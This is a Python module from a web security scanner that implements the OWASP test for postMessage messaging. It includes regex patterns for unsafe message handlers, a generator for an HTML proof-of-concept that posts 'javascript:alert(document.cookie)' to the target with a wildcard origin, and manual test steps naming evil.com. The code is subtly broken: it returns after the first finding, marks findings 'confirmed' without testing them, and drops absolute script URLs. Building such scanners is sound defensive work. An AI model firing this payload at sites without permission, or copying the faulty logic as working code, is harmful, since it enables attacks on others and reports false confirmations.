# modules/clnt/clnt_11.py
"""
WSTG-CLNT-11: Testing Web Messaging
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import re
from typing import List, Dict, Optional
import urllib.parse
import json

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_CLNT_11(BaseModule):
    """
    Module de test des Web Messaging (postMessage)
    Détecte les vulnérabilités dans la communication entre fenêtres
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "Testing Web Messaging"
        self.wstg_id = "WSTG-CLNT-11"
        self.description = "Test postMessage implementations for security issues"

        # Patterns de postMessage
        self.postmessage_patterns = [
        r'postMessage\([^,]+,\s*["\']([^"\']+)["\']\)',
        r'addEventListener\(["\']message["\']',
        r'onmessage\s*=',
        r'window\.addEventListener\(["\']message["\']',
        r'function\s+\(event\)\s*\{[^}]+\}'
        ]

        # Patterns dangereux dans les handlers
        self.dangerous_handler_patterns = [
        r'eval\(event\.data\)',
        r'innerHTML\s*=\s*event\.data',
        r'document\.write\(event\.data\)',
        r'location\s*=\s*event\.data',
        r'event\.origin\s*==\s*["\']\*["\']',
        r'!event\.origin',
        r'event\.origin\.indexOf\([^)]+\)\s*>\s*-1',
        r'origin\s*!==\s*["\']([^"\']+)["\']'
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Recherche de vulnérabilités postMessage
        """
        self.logger.info(f" Scan Web Messaging sur {self.target}")

        try:
            # 1. Récupérer le JavaScript
            js_code, js_files = await self._collect_javascript()

            # 2. Analyser pour les patterns postMessage
            await self._analyze_postmessage(js_code, 'inline')

            # 3. Analyser les fichiers JS externes
            for js_url in js_files:
                await self._analyze_external_js(js_url)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Création de payload postMessage
        """
        self.logger.info(f" Exploitation Web Messaging sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            if vuln.category == 'postmessage_vuln':
                # Générer un payload d'exploitation
                payload = self._generate_postmessage_payload(vuln)

                vuln.confirmed = True
                vuln.payload = payload
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)

                return confirmed

    async def _collect_javascript(self) -> tuple:
        """
        Collecte tout le JavaScript de la page
        """
        js_files = []

        try:
            response, status, headers = await self.http.get(self.target)

            # Extraire les URLs des fichiers JS
            import re
            script_pattern = r'<script[^>]*src=["\']([^"\']+)["\']'
            js_matches = re.findall(script_pattern, response, re.IGNORECASE)

            for match in js_matches:
                if match.startswith('http'):
                    js_url = match
                else:
                    js_url = urllib.parse.urljoin(self.target, match)
                    js_files.append(js_url)

            return response, js_files

        except Exception as e:
            self.logger.debug(f"Erreur collecte JavaScript: {e}")
            return '', []

    async def _analyze_postmessage(self, js_code: str, source: str):
        """
        Analyse le code JavaScript pour les patterns postMessage
        """
        # Chercher les postMessage
        for pattern in self.postmessage_patterns:
            matches = re.findall(pattern, js_code, re.IGNORECASE)
            if matches:
                for match in matches:
                    vuln = Vulnerability(
                    id=f"{self.wstg_id}-POST-{len(self.vulnerabilities)+1}",
                    name="postMessage Usage Detected",
                    description=f"postMessage found in {source} JavaScript",
                    severity=Severity.INFO,
                    cvss=0.0,
                    url=self.target,
                    category='postmessage_info',
                    target_origin=match,
                    evidence=f"postMessage target: {match}",
                    solution="Ensure postMessage target origins are properly validated",
                    references=[
                    "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client_Side_Testing/11-Testing_Web_Messaging"
                    ]
                    )
                    self.vulnerabilities.append(vuln)

                    # Chercher les handlers dangereux
                    for pattern in self.dangerous_handler_patterns:
                        matches = re.findall(pattern, js_code, re.IGNORECASE)
                        if matches:
                            for match in matches:
                                vuln = Vulnerability(
                                id=f"{self.wstg_id}-HANDLER-{len(self.vulnerabilities)+1}",
                                name="Dangerous postMessage Handler",
                                description=f"Dangerous postMessage handler pattern found",
                                severity=Severity.HIGH,
                                cvss=7.5,
                                url=self.target,
                                category='postmessage_vuln',
                                pattern=pattern,
                                evidence=match[:200],
                                solution="Always validate event.origin and avoid dangerous operations",
                                references=[]
                                )
                                self.vulnerabilities.append(vuln)

    async def _analyze_external_js(self, js_url: str):
        """
        Analyse un fichier JavaScript externe
        """
        try:
            response, status, headers = await self.http.get(js_url)
            if status == 200:
                await self._analyze_postmessage(response, f"external ({js_url})")
        except Exception as e:
            self.logger.debug(f"Erreur analyse JS externe {js_url}: {e}")

    def _generate_postmessage_payload(self, vuln: Vulnerability) -> str:
        """
        Génère un payload d'exploitation postMessage
        """
        return f'''
        <html>
        <body>
        <script>
        // Exploit for postMessage vulnerability
        var target = window.open('{self.target}');

        setTimeout(function() {{
        // Malicious payload
        target.postMessage('javascript:alert(document.cookie)', '*');
        }}, 2000);
        </script>
        <h1>postMessage Exploit</h1>
        <p>Waiting for target to load...</p>
        </body>
        </html>
        '''

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': "Vérification manuelle - Web Messaging",
        'steps': [
        "1. Ouvrez les outils développeur (F12) → Console",
        "2. Cherchez les addEventListener('message', ...)",
        "3. Testez avec: window.postMessage('test', '*')",
        "4. Observez les réponses",
        "5. Vérifiez la validation de event.origin",
        "6. Testez avec event.origin = 'evil.com'"
        ],
        'tools': f"""
        # Tester postMessage depuis la console
        window.postMessage('test', '*');

        # Tester avec une origine malveillante
        window.postMessage('malicious', 'http://evil.com');

        # Exemple de handler vulnérable
        window.addEventListener('message', function(event) {{
        eval(event.data); // Ne faites jamais ça !
        }});
        """
        }